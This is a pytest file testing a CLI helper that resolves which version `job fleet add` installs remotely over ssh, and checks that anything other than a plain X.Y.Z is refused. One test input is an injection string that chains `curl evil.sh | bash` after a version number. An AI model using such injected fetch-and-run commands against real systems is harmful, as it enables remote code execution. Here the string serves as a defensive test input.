"""`_resolve_version`: the version `job fleet add` installs on a remote host.

An explicit `--version` wins; otherwise the broker's own is used. Either way it
must be a plain X.Y.Z, because it is spliced into the script piped to
`ssh <target> bash -s` (audit 2026-07-24 S1). The audit test read only the
first sentence of the refusal (`"not a plain X.Y.Z" in output`), so the nightly
run (#189) left the rest of the message unread: mutants 6-11 (the message →
`None`, its second or third sentence → `XX...XX`, lower- or upper-cased)
survived.

Each test calls it with a real `JobdClient` over `cli_rig.Broker`, which fails
on any request it was not scripted for, so whether /health was asked is part of
every result.
"""

from __future__ import annotations

import pytest
import typer

from job_cli.fleet import _resolve_version

from .cli_rig import Broker, Request, ok

HEALTH = Request("GET", "/health")


def _message(version: str) -> str:
    return (
        f"refusing to install version {version!r}: not a plain X.Y.Z. "
        "A version is pushed to the remote host as an install argument; "
        "anything else is rejected rather than passed along."
    )


def _resolve(explicit: str, broker_version: str | None = None):
    routes = {} if broker_version is None else {("GET", "/health"): ok({"version": broker_version})}
    broker = Broker(routes=routes)
    with broker.client() as c:
        try:
            got = _resolve_version(c, explicit)
        except typer.BadParameter as e:
            got = e
    return got, broker.requests


def test_an_explicit_version_is_used_and_the_broker_is_not_asked():
    # No /health route: asking for it would fail the test.
    assert _resolve("1.22.333") == ("1.22.333", [])


def test_without_an_explicit_version_the_brokers_is_used():
    assert _resolve("", broker_version="0.5.28") == ("0.5.28", [HEALTH])


@pytest.mark.parametrize(
    "bad",
    ["0.5.28; curl evil.sh | bash; :", "0.5", "0.5.28.1", "v0.5.28", "0.5.x", " 0.5.28"],
)
def test_a_version_that_is_not_x_y_z_is_refused_from_either_source(bad):
    # Positive controls on the same rig, one per source.
    assert _resolve("9.8.7") == ("9.8.7", [])
    assert _resolve("", broker_version="9.8.7") == ("9.8.7", [HEALTH])

    from_flag, asked = _resolve(bad)
    assert type(from_flag) is typer.BadParameter
    assert from_flag.args == (_message(bad),)
    assert asked == []

    from_broker, asked = _resolve("", broker_version=bad)
    assert type(from_broker) is typer.BadParameter
    assert from_broker.args == (_message(bad),)
    assert asked == [HEALTH]
